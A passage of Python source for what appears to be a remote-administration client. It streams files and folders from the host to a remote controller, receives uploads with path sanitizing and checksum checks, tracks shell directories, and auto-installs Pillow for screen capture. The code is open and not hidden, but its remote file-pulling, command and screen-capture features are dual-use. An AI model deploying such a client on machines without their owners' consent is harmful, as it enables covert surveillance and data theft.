    if req_id is None or not _valid_req_id(req_id):
        return False
    state = _state_or_default(state)
    with state.canceled_lock:
        return req_id in state.canceled


def _forget_canceled(req_id, state=None):
    """Drop a canceled id and report why it was canceled (None if unknown)."""
    if req_id is None or not _valid_req_id(req_id):
        return None
    state = _state_or_default(state)
    with state.canceled_lock:
        return state.canceled.pop(req_id, None)


def _message_weight(item):
    """Estimate the memory a JSON message holds, including nested values."""
    total = 0
    stack = [item]
    while stack:
        value = stack.pop()
        if isinstance(value, str):
            total += len(value)
        elif isinstance(value, dict):
            for key, child in value.items():
                if isinstance(key, str):
                    total += len(key)
                stack.append(child)
        elif isinstance(value, (list, tuple)):
            stack.extend(value)
        elif value is None:
            total += 1
        else:
            total += 8
        if total > MAX_DEFERRED_BYTES:
            return total
    return total


def _defer_message(msg, state=None):
    """Queue a request that arrived during a command, within hard bounds.

    A controller that queues large uploads while a long command runs could
    otherwise grow this list without limit (each message can approach
    MAX_MSG). Rejecting excess requests with an error is better than an OOM
    on a phone or a small server.

    deferred_bytes is maintained incrementally: the old code re-walked every
    queued message on each insert (O(n^2) over a burst of queued uploads).
    """
    state = _state_or_default(state)
    if len(state.deferred) >= MAX_DEFERRED:
        return False
    weight = _message_weight(msg)
    if state.deferred_bytes + weight > MAX_DEFERRED_BYTES:
        return False
    state.deferred.append((weight, msg))
    state.deferred_bytes += weight
    return True


def _clear_deferred(state=None):
    """Drop everything queued for a link that is gone (O(1), not O(n) pops)."""
    state = _state_or_default(state)
    state.deferred.clear()
    state.deferred_bytes = 0


def _pop_deferred(state=None):
    """Pop the oldest queued message and keep the running byte total exact."""
    state = _state_or_default(state)
    weight, msg = state.deferred.popleft()
    state.deferred_bytes -= weight
    return msg


def recv_msg(conn, deadline=None):
    try:
        header = recv_exact(conn, 4, deadline=deadline)
        if header is None:
            return None
        size = int.from_bytes(header, 'big')
        if size > MAX_MSG:              # desynced/garbage stream - reconnect
            return None
        # Only the caller's absolute deadline (tunnel handshakes) bounds a
        # message.  File transfers are not cancelled by a throughput guess;
        # the controller decides when a transfer stops.
        payload = recv_exact(conn, size, stall=True, deadline=deadline)
        if payload is None:
            return None
        msg = json.loads(payload.decode('utf-8'))
        return msg if isinstance(msg, dict) else None    # garbage -> reconnect
    except (OSError, ValueError, RecursionError):
        # Deeply nested JSON raises RecursionError, which is a RuntimeError -
        # without catching it here the whole client exited on a bad message.
        return None


_WINDOWS_RESERVED_NAMES = (
    {'CON', 'PRN', 'AUX', 'NUL'}
    | {'COM{}'.format(i) for i in range(1, 10)}
    | {'LPT{}'.format(i) for i in range(1, 10)})

# A single C-level translate() replaces the former per-character Python loop
# in _safe_transfer_rel; every transfer entry calls that function.
_TRANSFER_PATH_BAD = {ord(c): '_' for c in '<>:"|?*'}
for _code in range(32):
    _TRANSFER_PATH_BAD[_code] = '_'
_TRANSFER_PATH_BAD[0x7f] = '_'
del _code


def _safe_transfer_rel(value):
    """Normalize a remote path so it can never escape the destination.

    Mirrors the controller's sanitizer.  Backslashes become separators,
    absolute prefixes are stripped, ".." is rejected, Windows-invalid
    characters and device names/ADS colons are rewritten.  Returns a
    POSIX-style relative path.
    """
    if not isinstance(value, str):
        return None
    value = value.replace('\\', '/').replace('\x00', '')
    if value.startswith('/'):
        value = value.lstrip('/')
    parts = []
    for part in value.split('/'):
        if part in ('', '.'):
            continue
        if part == '..':
            return None
        part = part.translate(_TRANSFER_PATH_BAD).rstrip(' .')
        if not part:
            continue
        if part.split('.', 1)[0].upper() in _WINDOWS_RESERVED_NAMES:
            part = '_' + part
        if len(part) > 240:
            return None
        parts.append(part)
    if not parts:
        return None
    result = '/'.join(parts)
    return result if len(result) <= 3000 else None


def _safe_join_under(base, rel):
    """Join a sanitized path and refuse to traverse an existing symlink."""
    current = base
    parts = rel.split('/')
    for index, part in enumerate(parts):
        current = os.path.join(current, part)
        if os.path.islink(current):
            raise OSError('refusing to write through symlink: {}'.format(current))
        last = index == len(parts) - 1
        if not last:
            if os.path.exists(current):
                if not os.path.isdir(current):
                    raise OSError('not a directory: {}'.format(current))
            else:
                os.mkdir(current)
    return current


def _scan_transfer_tree(path, top_name=None, cancel=None):
    """Build the manifest for a file/folder this client will upload.

    Returns None if ``cancel`` is set while walking a large tree.  The
    controller is the only side that can cancel; the client only obeys.
    """
    def stopped():
        return cancel is not None and cancel.is_set()

    if stopped():
        return None
    source = os.path.abspath(os.path.expanduser(path))
    warnings = []
    if os.path.islink(source):
        raise OSError('symbolic links are not sent; use the real folder')
    if os.path.isfile(source):
        info = os.stat(source)
        root = _safe_transfer_rel(top_name or os.path.basename(source))
        if not root:
            raise OSError('the file name is not safe to send')
        return {'source': source, 'kind': 'file', 'root': root,
                'entries': [],
                'files': [(root, source, int(info.st_size),
                           stat.S_IMODE(info.st_mode))],
                'total_files': 1, 'total_bytes': info.st_size,
                'warnings': warnings}
    if not os.path.isdir(source):
        raise OSError('not a regular file or folder')
    root = _safe_transfer_rel(top_name or os.path.basename(source.rstrip(
        os.sep))) or 'upload'
    entries = []
    files = []
    seen = set()
    total_files = 0
    total_bytes = 0

    def walk(base, rel_parent):
        """Depth-first and sorted exactly like os.walk(), but each directory
        entry is stat'ed at most once.

        The old loop used os.walk() (which already calls scandir) and then
        called os.path.islink() plus os.lstat() again for every file: three
        filesystem lookups per entry.  DirEntry carries the same information
        from one scandir, so a huge folder is now O(n) with a much smaller
        constant and no repeated syscalls.
        """
        nonlocal total_files, total_bytes
        try:
            with os.scandir(base) as scan:
                dirs = []
                files_here = []
                for entry in scan:
                    try:
                        is_dir = entry.is_dir()      # follows links, like os.walk
                    except OSError:
                        is_dir = False
                    if is_dir:
                        try:
                            is_link = entry.is_symlink()
                        except OSError:
                            is_link = False
                        dirs.append((entry.name, entry.path, is_link))
                        continue
                    try:
                        is_link = entry.is_symlink()
                    except OSError:
                        is_link = False
                    info = error = None
                    if not is_link:
                        try:
                            info = entry.stat(follow_symlinks=False)
                        except OSError as exc:
                            error = exc
                    files_here.append((entry.name, entry.path, is_link, info, error))
        except OSError:
            return True                  # os.walk(onerror=None) silently skips it
        kept = []
        for name, full, is_link in sorted(dirs, key=lambda item: item[0]):
            if stopped():
                return False
            if is_link:
                warnings.append('skipped symlink {}'.format(full))
                continue
            rel = _safe_transfer_rel(
                name if rel_parent is None else rel_parent + '/' + name)
            if not rel:
                warnings.append('skipped unsafe folder {}'.format(full))
                continue
            if rel in seen:
                warnings.append('skipped colliding folder {}'.format(full))
                continue
            seen.add(rel)
            entries.append({'path': rel, 'kind': 'dir'})
            kept.append((full, rel))
        for name, full, is_link, info, error in sorted(
                files_here, key=lambda item: item[0]):
            if stopped():
                return False
            if is_link:
                warnings.append('skipped symlink {}'.format(full))
                continue
            if error is not None:
                warnings.append('skipped {}: {}'.format(full, error))
                continue
            if not stat.S_ISREG(info.st_mode):
                warnings.append('skipped special file {}'.format(full))
                continue
            rel = _safe_transfer_rel(
                name if rel_parent is None else rel_parent + '/' + name)
            if not rel:
                warnings.append('skipped unsafe name {}'.format(full))
                continue
            if rel in seen:
                warnings.append('skipped colliding file {}'.format(full))
                continue
            seen.add(rel)
            mode = stat.S_IMODE(info.st_mode)
            entries.append({'path': rel, 'kind': 'file',
                            'size': int(info.st_size), 'mode': mode})
            files.append((rel, full, int(info.st_size), mode))
            total_files += 1
            total_bytes += int(info.st_size)
        for full, rel in kept:
            if not walk(full, rel):
                return False
        return True

    if not walk(source, None):
        return None
    if stopped():
        return None
    return {'source': source, 'kind': 'dir', 'root': root, 'entries': entries,
            'files': files, 'total_files': total_files,
            'total_bytes': total_bytes, 'warnings': warnings}


OUTGOING_TRANSFERS = _DEFAULT_STATE.outgoing
OUTGOING_LOCK = _DEFAULT_STATE.outgoing_lock


def _outgoing_key(req_id):
    return req_id if _valid_req_id(req_id) else None


def _outgoing_cancel(req_id, state=None):
    """Ask this link's running download worker to stop before its next chunk."""
    key = _outgoing_key(req_id)
    if key is None:
        return False
    state = _state_or_default(state)
    with state.outgoing_lock:
        event = state.outgoing.get(key)
    if event is None:
        return False
    event.set()
    return True


def _abort_outgoing_transfers(state=None):
    """Signal this link's download workers; its socket may be gone already."""
    state = _state_or_default(state)
    with state.outgoing_lock:
        events = list(state.outgoing.values())
        state.outgoing.clear()
    for event in events:
        event.set()


def _start_download_transfer(conn, req_id, real_path):
    """Run a streamed download off the read loop so cancel stays responsive."""
    key = _outgoing_key(req_id)
    cancel = threading.Event()
    state = getattr(conn, 'state', None) or _DEFAULT_STATE
    if key is not None:
        with state.outgoing_lock:
            old = state.outgoing.get(key)
            if old is not None:
                old.set()
            state.outgoing[key] = cancel

    def worker():
        try:
            _download_transfer(conn, req_id, real_path, cancel)
        except Exception:
            # A send/read failure has desynchronized or closed this link; the
            # main loop will see EOF and reconnect.  Never print a traceback
            # from a background transfer.
            pass
        finally:
            if key is not None:
                with state.outgoing_lock:
                    if state.outgoing.get(key) is cancel:
                        del state.outgoing[key]

    threading.Thread(target=worker, name='download-transfer',
                     daemon=True).start()


def _entry_batches(entries):
    """Yield manifest batches bounded by both item count and rough bytes."""
    batch = []
    size = 0
    for entry in entries:
        try:
            item_size = len(entry.get('path') or '') + 96
        except Exception:
            item_size = 128
        if batch and (len(batch) >= TRANSFER_ENTRY_BATCH
                      or size + item_size > TRANSFER_ENTRY_BYTES):
            yield batch
            batch = []
            size = 0
        batch.append(entry)
        size += item_size
    if batch:
        yield batch


def _download_transfer(conn, req_id, real_path, cancel=None):
    """Stream any file or folder to the controller.

    Every file uses this path, so file size is not capped.  The controller
    writes each file to a temporary name and atomically replaces the
    destination only after size and SHA-256 match.  No complete file is held
    in memory on either side.  Runs in a worker thread: the main read loop
    stays free to receive a cancellation (`stop`/Ctrl+Z) while this runs.
    """
    def canceled():
        return cancel is not None and cancel.is_set()

    def stop_early():
        try:
            send_msg(conn, {'type': 'transfer_abort', 'id': req_id,
                            'reason': 'canceled by the controller'})
            send_msg(conn, {'type': 'transfer_end', 'id': req_id})
        except OSError:
            pass

    if cancel is not None and cancel.is_set():
        stop_early()
        return
    try:
        plan = _scan_transfer_tree(real_path, cancel=cancel)
    except Exception as e:
        send_msg(conn, {'type': 'error', 'id': req_id,
                        'data': 'download failed: {}'.format(e)})
        return
    if plan is None or canceled():
        stop_early()
        return
    entries = plan.get('entries') or []
    # Stream unusually large manifests in batches: no count limit and no
    # single protocol message big enough to exhaust a phone's memory.
    # Always use transfer_entries batches, so the begin message stays small
    # regardless of how many files or how long the paths are.
    stream_entries = bool(entries)
    send_msg(conn, {'type': 'transfer_begin', 'id': req_id,
                    'direction': 'download', 'kind': plan['kind'],
                    'root': plan['root'],
                    'entries': [] if stream_entries else entries,
                    'entries_streamed': stream_entries,
                    'total_files': plan['total_files'],
                    'total_bytes': plan['total_bytes']})
    received = 0
    try:
        if stream_entries:
            for batch in _entry_batches(entries):
                if canceled():
                    stop_early()
                    return
                send_msg(conn, {'type': 'transfer_entries', 'id': req_id,
                                'entries': batch})
        for rel, source, size, mode in plan.get('files', []):
            if canceled():
                stop_early()
                return
            send_msg(conn, {'type': 'transfer_file_begin', 'id': req_id,
                            'path': rel, 'size': size, 'mode': mode})
            digest = hashlib.sha256()
            sent = 0
            try:
                with open(source, 'rb') as f:
                    while True:
                        if canceled():
                            stop_early()
                            return
                        chunk = f.read(TRANSFER_CHUNK)
                        if not chunk:
                            break
                        digest.update(chunk)
                        sent += len(chunk)
                        send_msg(conn, {
                            'type': 'transfer_chunk', 'id': req_id,
                            'data': base64.b64encode(chunk).decode('ascii')})
                        if sent and sent % (8 * 1024 * 1024) < TRANSFER_CHUNK:
                            send_msg(conn, {
                                'type': 'transfer_progress', 'id': req_id,
                                'received': received + sent,
                                'total': plan['total_bytes']})
            except OSError as e:
                send_msg(conn, {'type': 'transfer_abort', 'id': req_id,
                                'reason': 'could not read {}: {}'.format(
                                    source, e)})
                send_msg(conn, {'type': 'transfer_end', 'id': req_id})
                return
            send_msg(conn, {'type': 'transfer_file_end', 'id': req_id,
                            'path': rel, 'size': sent,
                            'hash': digest.hexdigest()})
            received += sent
        send_msg(conn, {'type': 'transfer_end', 'id': req_id})
    except OSError:
        # A socket error has already desynchronized the stream; let the main
        # loop shut this link down and reconnect.
        raise


def _serve_download_request(conn, msg, req_id, current_dir):
    """Answer one 'download' request.

    The current controller always sets ``stream``: files of every size and
    whole folders use the streamed protocol.  A request from an older
    controller without that flag keeps the old single-message reply only when
    the file is small enough for one protocol message.
    """
    raw_path = msg.get('path', '')
    if not isinstance(raw_path, str):
        send_msg(conn, {'type': 'error', 'id': req_id,
                        'data': 'download: path must be text'})
        return
    path = os.path.expanduser(raw_path)
    real_path = path if os.path.isabs(path) else os.path.join(current_dir, path)
    try:
        info = os.stat(real_path)
        if (stat.S_ISDIR(info.st_mode) or msg.get('stream')
                or not stat.S_ISREG(info.st_mode)
                or info.st_size > (MAX_MSG * 3) // 4):
            if not (stat.S_ISDIR(info.st_mode) or stat.S_ISREG(info.st_mode)):
                raise OSError('not a regular file or folder')
            _start_download_transfer(conn, req_id, real_path)
            return
        with open(real_path, 'rb') as f:
            raw = f.read((MAX_MSG * 3) // 4 + 1)
        if len(raw) > (MAX_MSG * 3) // 4:
            _start_download_transfer(conn, req_id, real_path)
            return
        data = base64.b64encode(raw).decode('ascii')
        send_msg(conn, {'type': 'file', 'id': req_id,
                        'name': os.path.basename(real_path),
                        'data': data})
    except Exception as e:
        try:
            send_msg(conn, {'type': 'error', 'id': req_id,
                            'data': 'download failed: {}'.format(e)})
        except OSError:
            pass


class _IncomingTransfer(object):
    """Client-side receive state for a streamed upload."""

    def __init__(self, msg, current_dir):
        self.kind = 'dir' if msg.get('kind') == 'dir' else 'file'
        self.entries = msg.get('entries') if isinstance(msg.get('entries'), list) else []
        try:
            self.total_files = max(0, int(msg.get('total_files') or 0))
        except (TypeError, ValueError):
            self.total_files = 0
        try:
            self.total_bytes = max(0, int(msg.get('total_bytes') or 0))
        except (TypeError, ValueError):
            self.total_bytes = 0
        self.received = 0
        self.files_done = 0
        self.error = ''
        self.handle = None
        self.tmp = None
        self.target = None
        self.expected_size = 0
        self.expected_hash = ''
        self.digest = None
        self.mode = None
        self.base = None
        self.single_target = None
        self.seen_targets = set()
        root = _safe_transfer_rel(msg.get('root') or '')
        if not root:
            self.error = 'the controller sent an unsafe destination name'
            return
        try:
            if self.kind == 'dir':
                self.base = _safe_join_under(current_dir, root)
                if not os.path.isdir(self.base):
                    os.mkdir(self.base)
                self.add_entries({'entries': self.entries})
            else:
                self.single_target = _safe_join_under(current_dir, root)
                if os.path.isdir(self.single_target):
                    self.error = 'destination is a folder: {}'.format(
                        self.single_target)
        except OSError as e:
            self.error = str(e)

    def add_entries(self, msg):
        if self.error or self.kind != 'dir' or not self.base:
            return
        entries = msg.get('entries')
        if not isinstance(entries, list):
            return
        try:
            for entry in entries:
                if isinstance(entry, dict) and entry.get('kind') == 'dir':
                    rel = _safe_transfer_rel(entry.get('path'))
                    if rel:
                        folder = _safe_join_under(self.base, rel)
                        if not os.path.isdir(folder):
                            os.mkdir(folder)
        except OSError as e:
            self.error = str(e)

    def start_file(self, msg):
        if self.error:
            return
        rel = _safe_transfer_rel(msg.get('path'))
        if not rel:
            self.error = 'the controller sent an unsafe file path'
            return
        try:
            self.expected_size = max(0, int(msg.get('size') or 0))
        except (TypeError, ValueError):
            self.error = 'invalid file size in transfer metadata'
            return
        self.expected_hash = str(msg.get('hash') or '')
        try:
            self.mode = int(msg.get('mode') or 0) & 0o777
        except (TypeError, ValueError):
            self.mode = None
        target = None
        try:
            if self.kind == 'file':
                target = self.single_target
                if target is None:
                    raise OSError('no destination for this file')
            else:
                target = _safe_join_under(self.base, rel)
            identity = os.path.normcase(os.path.abspath(target))
            if identity in self.seen_targets:
                self.error = 'duplicate destination path: {}'.format(rel)
                return
            self.seen_targets.add(identity)
            self.target = target
            parent = os.path.dirname(target) or os.getcwd()
            fd, self.tmp = tempfile.mkstemp(prefix='.cmon-in-', dir=parent)
            self.handle = os.fdopen(fd, 'wb')
            self.digest = hashlib.sha256()
        except OSError as e:
            self.error = 'could not create {}: {}'.format(
                target or rel, e)
            self._discard_file()

    def add_chunk(self, data):
        if self.error or self.handle is None:
            return
        try:
            raw = base64.b64decode(data, validate=True) if isinstance(data, str) else b''
        except Exception:
            self.error = 'invalid base64 in transfer'
            self._discard_file()
            return
        if not raw or len(raw) > MAX_TRANSFER_CHUNK:
            self.error = 'invalid transfer chunk size'
            self._discard_file()
            return
        try:
            self.handle.write(raw)
            self.digest.update(raw)
            self.received += len(raw)
        except OSError as e:
            self.error = 'write failed: {}'.format(e)
            self._discard_file()

    def end_file(self, msg=None):
        if self.handle is None:
            return
        try:
            self.handle.flush()
            os.fsync(self.handle.fileno())
        except OSError:
            pass
        try:
            self.handle.close()
        except OSError:
            pass
        self.handle = None
        digest = self.digest.hexdigest() if self.digest else ''
        ok = not self.error
        if ok:
            try:
                actual = os.path.getsize(self.tmp)
            except OSError:
                actual = -1
            if actual != self.expected_size:
                ok = False
                self.error = ('size mismatch for {} (expected {}, got {})'
                              .format(self.target, self.expected_size, actual))
            if ok and self.expected_hash and digest != self.expected_hash:
                ok = False
                self.error = 'checksum mismatch for {}'.format(self.target)
        if ok:
            if self.mode is not None and os.name != 'nt':
                try:
                    os.chmod(self.tmp, self.mode)
                except OSError:
                    pass            # a FAT/network mount may not support modes
            try:
                os.replace(self.tmp, self.target)
                self.tmp = None
                self.files_done += 1
            except OSError as e:
                ok = False
                self.error = 'could not save {}: {}'.format(self.target, e)
        if not ok:
            self._discard_file()
        self.expected_size = 0
        self.expected_hash = ''
        self.digest = None

    def abort(self, msg):
        if not self.error:
            self.error = str(msg.get('reason') or 'the controller aborted the transfer')
        self._discard_file()

    def _discard_file(self):
        if self.handle is not None:
            try:
                self.handle.close()
            except OSError:
                pass
            self.handle = None
        if self.tmp:
            try:
                os.remove(self.tmp)
            except OSError:
                pass
            self.tmp = None
        self.digest = None

    def finish(self):
        if self.handle is not None and not self.error:
            self.error = 'the transfer ended in the middle of a file'
        self._discard_file()
        if not self.error:
            if self.kind == 'file' and self.files_done != 1:
                self.error = 'the file was not completed'
            elif (self.kind == 'dir' and self.total_files
                  and self.files_done != self.total_files):
                self.error = ('upload incomplete ({} of {} files)'
                              .format(self.files_done, self.total_files))
        if self.error:
            return 'error', 'upload failed: {}'.format(self.error)
        where = self.base if self.kind == 'dir' else self.single_target
        return ('output',
                'Saved to {} ({} file{}, {} bytes)'.format(
                    where, self.files_done,
                    '' if self.files_done == 1 else 's', self.received))


INCOMING_TRANSFERS = _DEFAULT_STATE.incoming
INCOMING_LOCK = _DEFAULT_STATE.incoming_lock


def _incoming_key(req_id):
    return req_id if _valid_req_id(req_id) else None


def _incoming_begin(msg, req_id, current_dir, state=None):
    key = _incoming_key(req_id)
    if key is None:
        return
    state = _state_or_default(state)
    with state.incoming_lock:
        old = state.incoming.pop(key, None)
    if old is not None:
        old._discard_file()
    state.incoming[key] = _IncomingTransfer(msg, current_dir)


def _incoming_drop(req_id, state=None):
    key = _incoming_key(req_id)
    if key is None:
        return None
    state = _state_or_default(state)
    with state.incoming_lock:
        return state.incoming.pop(key, None)


def _abort_incoming_transfers(state=None):
    state = _state_or_default(state)
    with state.incoming_lock:
        transfers = list(state.incoming.values())
        state.incoming.clear()
    for transfer in transfers:
        transfer._discard_file()


def _handle_transfer_message(conn, msg, req_id, current_dir):
    """Feed one upload-protocol message to its receive state.

    Called both by the idle read loop and by run_command's control-message
    loop, so a long foreground command cannot make a background upload's
    chunks pile up in (or overflow) the deferred-request queue."""
    link = getattr(conn, 'state', None) or _DEFAULT_STATE
    mtype = msg.get('type')
    if mtype == 'transfer_begin':
        _incoming_begin(msg, req_id, current_dir, state=link)
        return
    key = _incoming_key(req_id)
    transfer = link.incoming.get(key) if key is not None else None
    if transfer is None:
        return
    if mtype == 'transfer_entries':
        transfer.add_entries(msg)
    elif mtype == 'transfer_file_begin':
        transfer.end_file()             # a previous file was truncated
        transfer.start_file(msg)
    elif mtype == 'transfer_chunk':
        transfer.add_chunk(msg.get('data'))
    elif mtype == 'transfer_file_end':
        transfer.end_file(msg)
    elif mtype == 'transfer_abort':
        transfer.abort(msg)
    elif mtype == 'transfer_end':
        transfer = _incoming_drop(req_id, state=link)
        if transfer is not None:
            rtype, text = transfer.finish()
            send_msg(conn, {'type': rtype, 'id': req_id, 'data': text})




def change_dir(command, current_dir, state=None):
    """Intercept a plain 'cd' so the directory persists between commands.
    Returns (new_dir, output_or_None), or None if it's not a plain cd.
    ``prev_dir`` is per link: 'cd -' in one controller never jumps to the
    directory another controller visited."""
    state = _state_or_default(state)
    cmd = command.strip()
    low = cmd.lower()
    if low != 'cd' and not low.startswith('cd '):
        return None
    if any(op in cmd for op in ('&&', '||', ';', '|')):
        return None  # compound command: let the shell run it

    target = cmd[2:].strip()
    if os.name == 'nt' and target.lower().startswith('/d '):   # Windows: cd /d C:\path
        target = target[3:].strip()
    if os.name != 'nt' and target:
        # Support shell-style quoting and backslash escapes in cd arguments
        # (`cd "a b"`, `cd a\ b`, `cd 'a\b'`). shlex.split must see the
        # quotes: stripping them first turned a literal backslash in a quoted
        # POSIX name into an escape and lost the character.
        try:
            import shlex
            parts = shlex.split(target)
            if len(parts) == 1:
                target = parts[0]
        except (ImportError, ValueError):
            if len(target) >= 2 and target[0] == target[-1] and target[0] in ('"', "'"):
                target = target[1:-1]
    elif len(target) >= 2 and target[0] == target[-1] and target[0] in ('"', "'"):
        target = target[1:-1]

    if target == '':
        return current_dir, current_dir      # bare 'cd' prints the directory

    target = os.path.expandvars(os.path.expanduser(target))
    if target == '-':                        # 'cd -' -> the previous directory
        if state.prev_dir and os.path.isdir(state.prev_dir):
            new_dir = state.prev_dir
            state.prev_dir = current_dir       # next 'cd -' swaps back
            return new_dir, new_dir
        return current_dir, 'cd: OLDPWD not set'

    new_dir = target if os.path.isabs(target) else os.path.join(current_dir, target)
    new_dir = os.path.normpath(new_dir)
    if os.path.isdir(new_dir):
        state.prev_dir = current_dir
        return new_dir, None
    if os.path.exists(new_dir):
        return current_dir, "cd: {}: Not a directory".format(target)
    return current_dir, "cd: {}: No such file or directory".format(target)


def _ensure_dependencies_impl():
    """Make sure Pillow (screen capture) is importable, installing it with
    pip when it is missing. Returns True if it is ready."""
    try:
        import PIL
    except ImportError:
        PIL = None

    # Stock iOS gives sandboxed Python apps no way to capture the screen (or
    # run a background shell); don't waste time trying to pip-install Pillow.
    if PIL is None and is_ios():
        print("[!] Screen capture is not available on stock iOS/iPadOS:")
        print("    Apple does not let a sandboxed Python app capture the screen,")
        print("    and background execution stops after ~30 seconds.")
        print("    This client only works fully on a jailbroken device with a")
        print("    full Python (pty + screencapture).")
        return False

    # Termux has a ready-made Pillow package; pip would have to compile it.
    if PIL is None and is_android():
        pkg = shutil.which('pkg')
        if pkg:
            print("[+] Pillow (screen capture) is missing - installing via Termux packages...")
            try:
                if subprocess.run([pkg, 'install', '-y', 'python-pillow'],
                                  timeout=600).returncode == 0:
                    pass
            except Exception as e:
                print("[!] pkg install failed: {}".format(e))
            try:
                import PIL
            except ImportError:
                PIL = None

    if PIL is None:
        print("[+] Pillow (screen capture) is not installed - trying to install it automatically...")
        python = sys.executable or 'python'

        # Bootstrap pip when even that is missing (fresh Windows Python,
        # pure Arch without python-pip, ...)
        try:
            has_pip = subprocess.run([python, '-m', 'pip', '--version'],
                                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                     timeout=60).returncode == 0
        except Exception:
            has_pip = False
        if not has_pip:
            print("[+] pip is missing too - trying to bootstrap it with ensurepip...")
            for bootstrap in ([python, '-m', 'ensurepip', '--upgrade'],
                              [python, '-m', 'ensurepip', '--upgrade', '--user']):
                try:
                    if subprocess.run(bootstrap, stdout=subprocess.DEVNULL,
                                      stderr=subprocess.DEVNULL, timeout=300,
                                      **_quiet_flags()).returncode == 0:
                        break
                except Exception:
                    pass

        # Try every way a machine may accept a pip install:
        #  - normal venv/Windows install
        #  - user site (works without root)
        #  - PEP 668 distros (Debian 12+, Ubuntu 23.04+, Arch/Omarchy, and
        #    Homebrew Python on macOS) block system pip, so also try the
        #    escape hatch, with and without --user
        attempts = [
            [python, '-m', 'pip', 'install', 'pillow'],
            [python, '-m', 'pip', 'install', '--user', 'pillow'],
            [python, '-m', 'pip', 'install', '--break-system-packages', 'pillow'],
            [python, '-m', 'pip', 'install', '--break-system-packages', '--user', 'pillow'],
        ]
        for cmd in attempts:
            try:
                print("[+] Running: {}".format(' '.join(cmd)))
                if subprocess.run(cmd, timeout=600, **_quiet_flags()).returncode == 0:
                    break
            except Exception as e:
                print("[!] Installer failed: {}".format(e))

        try:
            import PIL
        except ImportError:
            PIL = None

        # Last resort: the distro's own package manager (needs root)
        if PIL is None and not is_android() and hasattr(os, 'geteuid') and os.geteuid() == 0:
            for tool, cmd in (
                    ('pacman', ['pacman', '-S', '--noconfirm', '--needed',
                                'python-pillow', 'grim']),
                    ('apt-get', ['apt-get', 'install', '-y', 'python3-pil']),
                    ('dnf', ['dnf', 'install', '-y', 'python3-pillow']),
                    ('zypper', ['zypper', '--non-interactive', 'install', 'python3-Pillow'])):
                if not shutil.which(tool):
                    continue
                try:
                    print("[+] Running: {}".format(' '.join(cmd)))
                    subprocess.run(cmd, timeout=600)
                except Exception as e:
                    print("[!] {} failed: {}".format(tool, e))
                    continue
                try:
                    import PIL
                    break
                except ImportError:
                    continue

        # RHEL keeps Pillow in EPEL. Rather than enabling a third-party repo
        # behind the user's back, install pip and fetch Pillow from PyPI (the
        # same source the pip attempts above use). Works on stock RHEL 9/10.
        if PIL is None and shutil.which('dnf') and not is_android():
            if distro_info()[0] in ('rhel', 'centos', 'rocky', 'almalinux', 'ol'):
                print("[+] RHEL: Pillow is in EPEL; trying PyPI via pip instead...")
                for cmd in (['dnf', 'install', '-y', 'python3-pip'],
                            [python, '-m', 'pip', 'install', 'pillow']):
                    try:
                        if subprocess.run(cmd, timeout=600, capture_output=True,
                                          text=True,
                                          **_quiet_flags()).returncode != 0:
                            print("[!] Installer failed: {}".format(' '.join(cmd)))
                            break
                    except Exception as e:
                        print("[!] Installer failed: {}: {}".format(' '.join(cmd), e))
                        break
                try:
                    import PIL
                except ImportError:
                    pass

        try:
            import PIL
        except ImportError:
            print("[!] Could not install Pillow automatically. Install it by hand:")
            print("    Windows:           py -m pip install pillow")
            print("    macOS:             python3 -m pip install --break-system-packages --user pillow")
            print("    Arch Linux:        sudo pacman -S python-pillow grim")
            print("    Debian/Ubuntu:     sudo apt install python3-pil")
            print("    Fedora:            sudo dnf install python3-pillow")
            print("    RHEL/Rocky/Alma:   sudo dnf install python3-pip")
            print("                       python3 -m pip install --user pillow")
            print("    RHEL EPEL:         enable epel-release from dl.fedoraproject.org,")
            print("                       then sudo dnf install python3-pillow")
            print("    Android (Termux):  pkg install python-pillow")
            return False

    if is_android():
        print("[+] Pillow ready. Android screen capture needs root (su + screencap);")
        print("    commands, downloads, uploads and the interactive shell work without it.")
        return True

    if is_ios():
        print("[!] Screen capture is unavailable on stock iOS/iPadOS (screenshots and")
        print("    screen sharing will report this). Commands/files need a jailbroken device.")
        return False

    if is_macos():
        print("[+] Screen capture ready (Pillow {}; screencapture fallback).".format(PIL.__version__))
        print("    If captures show only the wallpaper, allow Screen & System Audio")
        print("    Recording for your terminal in System Settings > Privacy & Security.")
        print("    (The pane is called Screen Recording on older macOS.)")
        return True

    if sys.platform.startswith('linux') and os.environ.get('WAYLAND_DISPLAY'):
        desktop = os.environ.get('XDG_CURRENT_DESKTOP', 'unknown').split(':')[0]
        available = [t for t in ('grim', 'spectacle', 'scrot') if shutil.which(t)]
        print("[+] Wayland session ({}): capture helpers found: {}.".format(
            desktop, ', '.join(available) if available else 'none'))

    print("[+] Screen capture ready (Pillow {}).".format(PIL.__version__))
    return True


_ENSURE_LOCK = threading.Lock()
_ENSURE_READY = [False]
_ENSURE_LAST_TRY = [0.0]


def ensure_dependencies():
    """Check Pillow once, not on every capture.

    The old code re-ran the whole pip/apt install chain on every screenshot
    when Pillow could not be installed, so each capture stalled for minutes.
    A failed attempt is remembered for 10 minutes (a manual install while the
    client runs is still picked up afterwards)."""
    try:
        import PIL  # noqa: F401
        _ENSURE_READY[0] = True
        return True
    except ImportError:
        pass
    with _ENSURE_LOCK:
        if _ENSURE_READY[0]:
            return True
        if _ENSURE_LAST_TRY[0] and time.monotonic() - _ENSURE_LAST_TRY[0] < 600:
            return False
        _ENSURE_LAST_TRY[0] = time.monotonic()
        result = _ensure_dependencies_impl()
        _ENSURE_READY[0] = bool(result)
        return result


class CaptureError(RuntimeError):
    """Screen capture failed - carries the per-backend details so the
    controller can show what was tried and how to fix it."""

    def __init__(self, message, attempts):
        super().__init__(message)
        self.attempts = attempts


def distro_info():
    """(distro id, pretty name) for the current machine."""
    if is_android():
        return 'android', android_name()
    if is_ios():
        return 'ios', ios_name()
    if is_macos():
        return 'macos', macos_name()
    if not sys.platform.startswith('linux'):
        return (platform.system().lower() or 'unknown',
                '{} {}'.format(platform.system(), platform.release()))
    try:
        with open('/etc/os-release') as f:
            info = dict(line.strip().split('=', 1) for line in f if '=' in line)
        distro_id = info.get('ID', 'linux').strip('"').lower()
        name = info.get('PRETTY_NAME', info.get('NAME', 'Linux')).strip('"')
        return distro_id, name
    except Exception:
        return 'linux', 'Linux'


def _imagemagick_command():
    """ImageMagick's CLI name varies: IM7 unifies it as 'magick import', and
    Debian/Ubuntu ship only versioned names (magick-im7.q16 / import-im7.q16).
    None means ImageMagick is not usable here."""
    exe = shutil.which('magick') or shutil.which('magick-im7.q16')
    if exe:
